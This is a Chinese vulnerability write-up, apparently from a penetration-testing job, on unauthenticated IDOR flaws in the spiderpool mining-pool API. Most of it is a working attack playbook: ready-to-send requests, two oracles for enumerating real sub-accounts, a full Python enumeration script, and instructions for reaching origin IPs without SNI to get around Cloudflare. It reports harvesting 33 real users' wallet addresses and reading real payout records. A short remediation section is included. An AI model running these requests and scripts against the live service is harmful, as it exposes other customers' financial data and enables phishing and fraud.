# spiderpool 矿池 API 子账号未授权 IDOR（hashrate / subaccount 数据面 / 出金流水面）

> 条目 code: `spiderpool-api-subaccount-unauth-idor-hashrate-wallet`
> 覆盖 finding 1695（整族未鉴权读）、finding 1698（双 oracle 枚举 33 个真实子账号 + 钱包泄露）、
> finding 1699（真实出金/划转流水跨租户读取，非空实测），同 task#36，同一攻击面合并维护。

## 0. 一句话

`/v1/sp/hashrate/*`、`/v1/subaccount/*`、`/v1/sp/subaccount/*` 下的一批只读接口**没有任何鉴权**，
资源键 `subAccount` 由客户端随意指定，服务端不校验“调用方是否拥有该子账号”。
匿名即可读他人子账号算力曲线、矿机/工作组统计、**多币种收款钱包地址**、支付与划转流水，
并可用两个独立 oracle 批量枚举真实子账号名录。

## 1. 前置条件

- 只需 HTTPS 可达 `api.spiderpool.com`（或其源站 IP）。
- 无需账号 / Cookie / Session / Token / Authorization / 签名。
- 两个信道都可用（实测结果一致）：
  - Cloudflare 前置：`https://api.spiderpool.com`
  - 源站直连：`54.215.139.131` 或 `52.9.12.99:443` + `Host: api.spiderpool.com` + **禁用 SNI**（裸 ssl，不设 server_hostname）
- 本机有 TUN/全局代理时：curl 加 `--noproxy '*'`，python requests 设 `trust_env=False`，证书加 `verify=False`。

## 2. 核心复现（三步判定，缺一不可）

### 2.1 正例：读真实子账号算力曲线

```http
GET /v1/sp/hashrate/user/hashRateChart?subAccount=test1 HTTP/1.1
Host: api.spiderpool.com
User-Agent: Mozilla/5.0
Accept: application/json
```

响应 200（截取）：

```json
{"success":true,"code":"SUCCESS","msg":"Success","data":[
  {"hashRate":"0","secondTimestamp":1791590400,"subAccount":"test1","lastShareTime":...},
  {"hashRate":"418409783739994.2637037037","staleRate":"0.002361",
   "secondTimestamp":1791849600,"subAccount":"test1","lastShareTime":1791909250},
  ... 共 30 个时间点（逐日/逐小时序列）
]}
```

### 2.2 阴性对照：伪造名全 0

```http
GET /v1/sp/hashrate/user/hashRateChart?subAccount=abc HTTP/1.1
Host: api.spiderpool.com
```

```json
{"success":true,"code":"SUCCESS","data":[{"hashRate":"0","subAccount":"abc", ...} x30]}
```

实测对照名：`abc` / `test2` / `test01` / `btc` / `spiderpool` / `admin` → 全部 `"hashRate":"0"`（早期批次；后续字典扫描证明其中多个名字后来可命中，见第 10 节——判据必须以**同一时刻的自身对照**为准）。
**同一时刻同一调用方，真实名非 0、伪造名全 0 → 数据确属该 subAccount，非公共数据。**

### 2.3 排除 token / 代理层干扰

```http
GET /v1/sp/hashrate/user/hashRateChart?subAccount=test1 HTTP/1.1
Host: api.spiderpool.com
token: deadbeef
```

响应与不带 token 时**逐字节一致**，仍含 `hashRate: 418409783739994.2637037037`。
→ 鉴权缺失在应用层，与 Cookie/Token/CF 无关。

## 3. 钱包与子账号元信息（核心泄露点）

```http
GET /v1/subaccount/getSubaccountInfoByCoin?subaccount=test1&coin=btc HTTP/1.1
Host: api.spiderpool.com
User-Agent: Mozilla/5.0
Accept: application/json, text/plain, */*
```

响应 200：

```json
{"code":"SUCCESS","data":[{
  "subaccountType":1,
  "subaccount":"test1",
  "walletAddress":"bc1pfnew…2ncqm",
  "fbWalletAddress":null,
  "nmcWalletAddress":"",
  "vcashWalletAddress":"",
  "realtimeHashrate":"0",
  "avgHashrate1440":"0",
  "activeWorkerNum":0,
  "inactiveWorkerNum":0,
  "lostWorkerNum":0,
  "coin":"btc"
}]}
```

- 实测返回的是**真实子账号的 BTC 收款地址**（正文一律脱敏，只保留前后各数位）。
- 该接口同时返回 `fb/nmc/vcash/doge/bel` 等多币种钱包字段与 `realtimeHashrate`、`active/inactive/lostWorkerNum`。
- `coin` 可替换为其他币种重复请求。

### 3.1 枚举 oracle A：lastShareTime vs secondTimestamp（单发、最稳）

```http
GET /v1/sp/hashrate/user/realHashRate?subAccount=admin HTTP/1.1
Host: api.spiderpool.com
```

真实账号（历史值）：

```json
{"success":true,"code":"SUCCESS","data":{"hashRate":"0","secondTimestamp":1794300136,
  "subAccount":"admin","lastShareTime":1793210116}}
```

伪造名（等于当前秒）：

```http
GET /v1/sp/hashrate/user/realHashRate?subAccount=zzzz9999ns
```
```json
{"success":true,"code":"SUCCESS","data":{"secondTimestamp":1794300030,
  "subAccount":"zzzz9999ns","lastShareTime":1794300030}}
```

判据：**`lastShareTime < secondTimestamp`（明显落后，历史最后一次 share）→ 账号存在；
`lastShareTime == secondTimestamp`（服务端按当前时间兜底）→ 账号不存在。**
优点：不依赖该账号是否绑定了钱包，任何有历史 share 的账号都能命中。

### 3.2 枚举 oracle B：walletAddress 非空（决定性，带支付标识）

```http
GET /v1/subaccount/getSubaccountInfoByCoin?subaccount=zzzz9999ns&coin=btc
→ {"code":"SUCCESS","data":[{"subaccount":"zzzz9999ns","walletAddress":"", ...}]}
```

判据：**真实子账号 → walletAddress 非空（或 realtimeHashrate/workerNum 非 0）；不存在的名字 → 空钱包默认模板。**
接口无频率限制迹象（实测 ~0.12s/请求无 429），可低成本批量筛子账号名，再叠加第 5 节接口批量导出。

## 4. 同族无鉴权只读接口清单（全部实测 200 + 业务数据）

```http
GET /v1/sp/hashrate/user/groupHashRateWorkerCountInfos?subAccount=test1
→ {"success":true,"data":[{"userName":"test1","groupId":-1,
     "groupInfo":{"workerGroupName":"all","coin":"btc"},
     "countInfo":{"subAccount":"test1","totalWorkerCount":0}},
   {"userName":"test1","groupId":0,"groupInfo":{"workerGroupName":"nogroup","coin":"btc"}}]}

GET /v1/sp/hashrate/worker/list?subAccount=test1
→ {"success":true,"data":{"workerCount":{"subAccount":"test1","totalWorkerCount":0,
     "onlineWorkerCount":0,"offlineWorkerCount":0},
   "workerPage":{"total":0,"records":[]}}}

GET /v1/sp/hashrate/worker/hashRateChart?subAccount=test1&workerName=x
→ {"success":true,"data":[{"subAccount":"test1","workerName":"x","hashRate":"0",...}]}

GET /v1/sp/hashrate/user/realHashRate?subAccount=test1
→ {"success":true,"data":{"hashRate":"0","staleRate":"0","rejectRate":"0",
     "secondTimestamp":1794299754,"subAccount":"test1","lastShareTime":1792920223}}

GET /v1/sp/hashrate/user/userFullHashRate?subAccount=<name>          → 200 业务结构
GET /v1/sp/hashrate/user/groupHashRateWorkerCountInfos?subAccount=<name> → 200 业务结构
GET /v1/sp/hashrate/pool/hashRateChart?coin=btc                      → 200 全池逐日算力（实测 ~8.1e19 H/s）

GET /v1/sp/subaccount/queryPaymentRecord?subaccount=test1&coin=btc&pageNumber=1&pageSize=10
→ 200 {"code":200,"msg":"Success","data":{"total":0,"list":[]},"success":true}
  （test1 无流水；同接口 subaccount=admin 返回真实非空流水，见第 12 节）

GET /v1/sp/subaccount/queryTransferToRecord?subaccount=test1&coin=btc&pageNum=1&pageSize=10
→ 同结构，无鉴权（本目标该账号流水为空）
```

注意参数大小写不一致：`getSubaccountInfoByCoin` / `queryPaymentRecord` / `queryTransferToRecord` 用 **`subaccount`**（全小写），
`/v1/sp/hashrate/*` 系列用 **`subAccount`**（驼峰）。传错时接口不报错、返回全 0，容易被误判为"无此账号"。

## 5. 批量枚举脚本

见本条目附带的 `spiderpool_subaccount_unauth_idor.py`。用法：

```bash
python spiderpool_subaccount_unauth_idor.py --base https://api.spiderpool.com --names names.txt --delay 1.0
# 单发确认 + 阴性对照（--self-test）
python spiderpool_subaccount_unauth_idor.py --self-test
```

建议的扫描逻辑（finding 1698 实测形态）：
1. 先对字典每个名字打 `getSubaccountInfoByCoin(coin=btc)`，`walletAddress` 非空即记录；
2. 对钱包为空的名字再打 `realHashRate`，用 `lastShareTime != secondTimestamp` 作为第二 oracle，防止"存在但未绑钱包"的账号漏报；
3. 每个命中名重复查询一次，钱包值一致才计入，排除默认模板/缓存回退；
4. 间隔 0.12s~1s，遇 429/403 退避或换源站直连。

## 6. 利用边界（实测阴性结论，别再试）

| 接口 | 方法 | 匿名结果 |
|---|---|---|
| /v1/sp/subaccount/modifyWalletAddress | POST | `{"code":"token_invalid","msg":"Session timed out. Please go back and try again"}` |
| /v1/sp/subaccount/switchSubaccountStatus | POST | `token_invalid` |
| /v1/sp/subaccount/changeDeductible | POST | `token_invalid` |
| /v1/sp/subaccount/createSubaccount | POST | `token_invalid` |
| /v1/sp/subaccount/updateOfflinePushStatus | POST | `{"code":"AUTH_ERROR","msg":"Login token is false"}` |
| /v1/sp/approval/editApprovalConfig | POST | `AUTH_ERROR` |
| /v1/subaccount/subAccountObserverLink?coin=btc&subaccount=x&type=newSign | GET | `{"msg":"Please log again","code":"AUTH_ERROR"}` |
| /v1/sp/subaccount/totalRealtimeHashrate?subaccount=x&coin=btc | GET | `AUTH_ERROR` |
| /v1/sp/hashrate/fUser/fUserHashRateAndWorkerCount | GET | `AUTH_ERROR` |
| /v1/sp/subaccount/getAllSubAccount、getAccountInfo | GET | `AUTH_ERROR` |

**结论：数据面全裸、写接口全堵。危害上限是跨租户只读，不能直接改收款地址/接管账号。**

补充观察：公开算力榜 `GET /v1/sp/share/queryOneHourDataPage?coin=btc&pageSize=100`
返回 624 条近一小时记录，含 `userId`（32 位 hex）、脱敏 `userName`、`shareAccept`、`hashrate`；
其 `userId` 代入 `subaccount` 参数**不命中**（两套 namespace 不同），不要混用。

## 7. 危害

1. 跨租户算力/在线状态泄露（可推断矿场规模与在线率）。
2. **子账号名录 + 收款钱包地址泄露** → 平台账号与链上地址强关联，可用于定向社工、伪造付款通知、钱包替换钓鱼、资金流追踪（链上反查运营主体）。
3. 双 oracle 枚举 → 低成本批量收集有效租户名，再叠加 worker/list、paymentRecord 批量导出。
4. 目标子账号有流水时，`queryPaymentRecord` / `queryTransferToRecord` 可直接读支付与内部划转记录（finding 1699 已取到非空真实流水）。

## 8. 修复建议（给防守方）

1. 对 `/v1/subaccount/*`、`/v1/sp/hashrate/*`、`/v1/sp/subaccount/*` 统一加鉴权：从会话取当前用户，校验 `subAccount` 归属，禁止直接信任客户端传入值查库。
2. 若 `getSubaccountInfoByCoin` 需支持观察者链接，强制校验 `sign`/observerToken 与子账号的绑定关系及有效期。
3. 钱包地址按最小必要返回，公开视图脱敏（前 4 后 4）。
4. 对同一来源的枚举行为限速与告警（当前该接口无限速，可做高频 oracle）。
5. 不存在账号时不要把 `lastShareTime` 设为当前时间（该兜底值本身就是存在性 oracle）。
6. 流水接口（queryPaymentRecord/queryTransferToRecord）必须校验会话与 subaccount 归属，并加审计与频率限制。

## 9. 附：probe 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
spiderpool 子账号未授权 IDOR probe / 枚举
用法:
  python spiderpool_subaccount_unauth_idor.py --self-test
  python spiderpool_subaccount_unauth_idor.py --base https://api.spiderpool.com --names names.txt --delay 1.0
注意: 仅用于授权测试。默认 1s 间隔，遇 429/403 请退避。
"""
import argparse, json, ssl, sys, time
import urllib.request, urllib.parse, urllib.error

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def http_get(url, host=None, raw_sni=False, timeout=20):
    """host: 覆盖 Host 头(源站直连用); raw_sni: 裸 TLS 不发送 SNI"""
    req = urllib.request.Request(url, headers={
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
    })
    if host:
        req.add_header("Host", host)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.urlopen(req, timeout=timeout, context=ctx).read().decode("utf-8", "replace")


def raw_source_get(ip, host, path, timeout=20):
    """源站直连: IP + Host 头 + 禁用 SNI（绕 CF 挑战页）"""
    import http.client
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    conn = http.client.HTTPSConnection(ip, 443, timeout=timeout, context=ctx)
    # 关键: 不传 server_hostname 的等价做法 —— 直接使用 IP 建连, 不设置 SNI
    conn.request("GET", path, headers={"Host": host, "User-Agent": UA,
                                       "Accept": "application/json"})
    return conn.getresponse().read().decode("utf-8", "replace")


def probe_name(base, name, coin="btc", ip=None, host=None):
    """返回 (exists, detail)。exists 判据: 钱包非空 或 算力非 0。"""
    q = urllib.parse.urlencode({"subaccount": name, "coin": coin})
    path = "/v1/subaccount/getSubaccountInfoByCoin?" + q
    try:
        body = (raw_source_get(ip, host, path) if ip
                else http_get(base.rstrip("/") + path))
        j = json.loads(body)
        d = (j.get("data") or [{}])[0]
        wallet = (d.get("walletAddress") or "") + (d.get("fbWalletAddress") or "")
        hr = str(d.get("realtimeHashrate") or "0")
        exists = bool(wallet) or hr not in ("0", "0.0", "0.00", "")
        return exists, {"wallet_len": len(wallet), "realtimeHashrate": hr,
                        "activeWorkerNum": d.get("activeWorkerNum"),
                        "raw_head": body[:200]}
    except Exception as e:
        return None, {"error": repr(e)}


def real_hashrate(base, name, ip=None, host=None):
    """oracle A: lastShareTime < secondTimestamp 视为账号存在。返回 (exists, detail)。"""
    q = urllib.parse.urlencode({"subAccount": name})
    path = "/v1/sp/hashrate/user/realHashRate?" + q
    body = (raw_source_get(ip, host, path) if ip
            else http_get(base.rstrip("/") + path))
    j = json.loads(body)
    d = j.get("data") or {}
    last, now = d.get("lastShareTime"), d.get("secondTimestamp")
    exists = None
    if isinstance(last, (int, float)) and isinstance(now, (int, float)):
        exists = last != now
    return exists, {"hashRate": d.get("hashRate"), "lastShareTime": last,
                    "secondTimestamp": now}


def chart(base, name, ip=None, host=None):
    q = urllib.parse.urlencode({"subAccount": name})
    path = "/v1/sp/hashrate/user/hashRateChart?" + q
    body = (raw_source_get(ip, host, path) if ip
            else http_get(base.rstrip("/") + path))
    j = json.loads(body)
    pts = j.get("data") or []
    nz = [p for p in pts if str(p.get("hashRate", "0")) not in ("0", "0.0", "")]
    return {"points": len(pts), "nonzero": len(nz),
            "max": max([float(p["hashRate"]) for p in nz], default=0.0),
            "lastShareTime": pts[-1].get("lastShareTime") if pts else None}


def self_test(base, ip=None, host=None):
    print("[*] 正例 test1")
    try:
        print("    chart:", chart(base, "test1", ip, host))
        print("    realHashRate:", real_hashrate(base, "test1", ip, host))
    except Exception as e:
        print("    chart error:", e)
    print("[*] 阴性对照 abc / zzzz9999ns")
    for n in ("abc", "zzzz9999ns"):
        try:
            print("   ", n, chart(base, n, ip, host), real_hashrate(base, n, ip, host))
        except Exception as e:
            print("   ", n, "error:", e)
    print("[*] 钱包 oracle")
    for n in ("test1", "zzzz9999ns"):
        print("   ", n, probe_name(base, n, ip=ip, host=host))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://api.spiderpool.com")
    ap.add_argument("--ip", default=None, help="源站 IP（绕 CF，需配合 --host）")
    ap.add_argument("--host", default="api.spiderpool.com")
    ap.add_argument("--names", default=None, help="子账号名字典，每行一个")
    ap.add_argument("--delay", type=float, default=1.0)
    ap.add_argument("--coin", default="btc")
    ap.add_argument("--self-test", action="store_true")
    a = ap.parse_args()

    if a.self_test or not a.names:
        return self_test(a.base, a.ip, a.host)

    names = [x.strip() for x in open(a.names, encoding="utf-8") if x.strip()]
    hits = []
    for i, n in enumerate(names, 1):
        ex, det = probe_name(a.base, n, a.coin, a.ip, a.host)
        if not ex:
            ex2, det2 = real_hashrate(a.base, n, a.ip, a.host)
            det = {"wallet": det, "realHashRate": det2}
            ex = ex2
        print(f"[{i}/{len(names)}] {n} -> {ex} {det}")
        if ex:
            hits.append(n)
            try:
                print("     chart:", chart(a.base, n, a.ip, a.host))
            except Exception as e:
                print("     chart error:", e)
        time.sleep(a.delay)
    print("\n[+] 有效子账号 %d/%d: %s" % (len(hits), len(names), ", ".join(hits)))


if __name__ == "__main__":
    main()
```

## 10. finding 1698 追加实测：双 oracle 批量枚举（2026-11-10 08:40–08:50 UTC）

环境：Windows 执行机，python requests（verify=False）直连 `https://api.spiderpool.com`（CF 前置），
全程无 Cookie/Token/Authorization；原始输出落盘于本任务工作目录（probe_endpoints.txt / oracle_compare.txt /
enum_realtime.json / wallet_scan.json / control_out.txt）。

### 10.1 存在性 oracle 对照（决定性）

| 请求 | 关键回显 | 判定 |
|---|---|---|
| `realHashRate?subAccount=admin` | `lastShareTime=1793210116`，`secondTimestamp=1794300136` | 存在（差 ~109 万秒） |
| `realHashRate?subAccount=zzzz9999ns` | `lastShareTime=1794300030`，`secondTimestamp=1794300030` | 不存在（两值相等） |
| `realHashRate?subAccount=test1` | `lastShareTime=1792920223`，`secondTimestamp=1794300028` | 存在 |

### 10.2 钱包 oracle 批量结果

- 用常见账号字典逐个请求 `getSubaccountInfoByCoin?subaccount=<name>&coin=btc`（间隔约 0.12s），
  **命中 33 个真实子账号**，全部返回非空 `walletAddress`，包括：
  `admin`、`btc1`、`btc01`、`btc123`、`btctest1`、`test1`、`test2`、`test01`、`guest`、`ceshi`、
  `spiderpool`、`miner`、`qwerty` 等（完整 33 条见任务工作目录 `wallets_out.txt`）。
  钱包地址为正常 BTC 地址格式（`1…` / `3…` / `bc1q…` / `bc1p…`），本条目内一律脱敏为前后各数位。
- **阴性对照**：12 个随机名（如 `xkqzt7381vz`）+ `demo`、`zzzz9999ns` → `walletAddress` 全为 `""`。
- **稳定性**：同一真实名（如 `qwerty`）重复查询两次，钱包值完全一致 → 排除默认模板/随机回退。
- 结论：33 条命中不是误报，构成跨租户的**账号名录枚举 + 支付标识（钱包地址）泄露**。

### 10.3 同批确认的其他未鉴权读

```http
GET /v1/sp/hashrate/user/hashRateChart?subAccount=test1        → 200，峰值 418409783739994.26
GET /v1/sp/hashrate/worker/list?subAccount=test1&coin=btc      → 200，workerCount/workerPage
GET /v1/sp/hashrate/pool/hashRateChart?coin=btc                → 200，全池逐日 ~8.1e19 H/s
GET /v1/sp/hashrate/user/userFullHashRate?subAccount=<name>    → 200
GET /v1/sp/hashrate/worker/hashRateChart?subAccount=<name>     → 200
GET /v1/sp/hashrate/user/groupHashRateWorkerCountInfos?subAccount=<name> → 200
```

写接口（`modifyWalletAddress` 等）仍被 login token 拦截，**未取得写权限**。

## 11. 失败排查（常见假阴性）

1. **参数大小写错**：`/v1/sp/hashrate/*` 必须 `subAccount`，`getSubaccountInfoByCoin` / `queryPaymentRecord` / `queryTransferToRecord` 必须 `subaccount`。传错不报错、返回全 0 模板。
2. **分页参数写错**：`queryPaymentRecord` 用 `pageNumber`+`pageSize`；`queryTransferToRecord` 用 `pageNum`+`pageSize`。漏参数时可能 400 或空列表。
3. **被代理页/CF 挑战页骗了**：本机 TUN/fake-IP/全局代理时 curl 不加 `--noproxy '*'` 会拿到 198.18.x 或 HTML 拦截页；先看 `Content-Type` 与响应体前缀，别只看状态码。
4. **只试了伪造名**：`abc`、`test2`、`admin` 在早期批次可能是空模板，但账号是否绑定钱包/是否有历史 share 会变化。判据必须用**同一时刻的正例+伪造名对照**，且两个 oracle 交叉验证。
5. **SNI 被劫持**：`*.spiderpool.com` 若被本地 mihomo 之类接管，`--resolve` 直连源站会失败；改用裸 SSL 不设 SNI + `Host` 头（脚本 `raw_source_get`）。
6. **只打 www**：注册/登录在 `www.spiderpool.com`，业务数据面在 `api.spiderpool.com`，两者的限流与鉴权行为不同，必须分别打。
7. **把公开榜 userId 当子账号名**：`queryOneHourDataPage` 的 `userId` 是 32 位 hex，与 `subaccount` 不同 namespace，代入必然不命中。
8. **流水接口返回 total=0 就判"无漏洞"**：错误。先换有结算历史的活跃子账号（如 admin 命中过非空流水），并用同刻其它账号做空白对照；空列表只说明该账号无流水，不说明接口有鉴权。

## 12. finding 1699 追加实测：真实出金/内部归集流水跨租户读取（2026-11-10 08:50 UTC）

### 12.1 结论

`queryPaymentRecord` / `queryTransferToRecord` 与算力面同属未鉴权族，`subaccount` 完全由调用方指定。
本次用 `subaccount=admin` 首次取到**非空真实流水**，可读字段：
付款时间 `paymentDate`、收款标识 `paymentAddress`、金额 `paymentMoney`、内部流水号 `txId`、
业务类型 `paymentBizType`（`inner_transfer` / `Assets Aggregation`）、状态 `paymentStatus`。

### 12.2 请求与回显（正文已对收款标识局部脱敏）

```http
GET /v1/sp/subaccount/queryPaymentRecord?subaccount=admin&coin=btc&pageNumber=1&pageSize=10 HTTP/1.1
Host: api.spiderpool.com
Accept: application/json
User-Agent: Mozilla/5.0
```

```http
HTTP/1.1 200
{"code":200,"msg":"Success","t":1794300618009,"data":{"total":1,"list":[
  {"coin":"btc","paymentDate":1760698588000,
   "paymentAddress":"wz1841****4153",
   "paymentMoney":"0.00000019",
   "txId":"1979139442511147008",
   "explorer":null,
   "paymentBizType":"inner_transfer",
   "paymentBizTypeStr":"Assets Aggregation",
   "paymentStatus":1,
   "errorMsg":null,
   "confirmedAt":0}
]},"success":true}
```

同族划转记录（该账号本批为空，但同样无鉴权、参数客户端可控）：

```http
GET /v1/sp/subaccount/queryTransferToRecord?subaccount=admin&coin=btc&pageNum=1&pageSize=10 HTTP/1.1
Host: api.spiderpool.com
Accept: application/json
```

```http
HTTP/1.1 200
{"code":200,"msg":"Success","data":{"total":0,"list":[]},"success":true}
```

### 12.3 判据（必须带阴性对照）

- 命中：`HTTP 200` + `code=200` + `data.total>0` + `list[i].paymentMoney/paymentAddress/txId` 非空。
- 阴性对照（同刻执行）：`subaccount=btctest1` / `spiderpool` / `test1` / 随机名 → `total=0`、`list=[]`。
  这一步用于排除"接口对任何名字都返回同一份默认模板"。
- 稳定性：同一 `subaccount` 重复请求，金额/流水号/收款标识应一致。
- 仅命中 `admin` 而非全名字都有数据，说明数据确属该子账号，服务端按客户端传参查库。

### 12.4 危害与边界

- 与钱包泄露（第 3 节）互补，可拼成「子账号 → 收款/出金标识 → 金额/时间/状态/流水号」完整画像，
  用于链上反查运营主体、伪造付款通知、定向社工。
- **仍不能动钱**：`modifyWalletAddress`、`selfTransfer` 等写接口实测 `token_invalid` / `AUTH_ERROR`，
  出金动作仍被登录态阻断。本漏洞危害为跨租户只读（信息泄露）。
- 金额字段是字符串，注意不要用 float 解析而丢失精度（本例为 0.00000019）。

### 12.5 证据索引

traffic：`1794300617-1169`、`1794300601-1162`（admin 非空）；
`1794299926-0914`（spiderpool 空）；`1794300628-1175`（btctest1 空）；`1794299815-0854`（划转接口）。
finding_id：1699（本段），1695/1698（前两段）。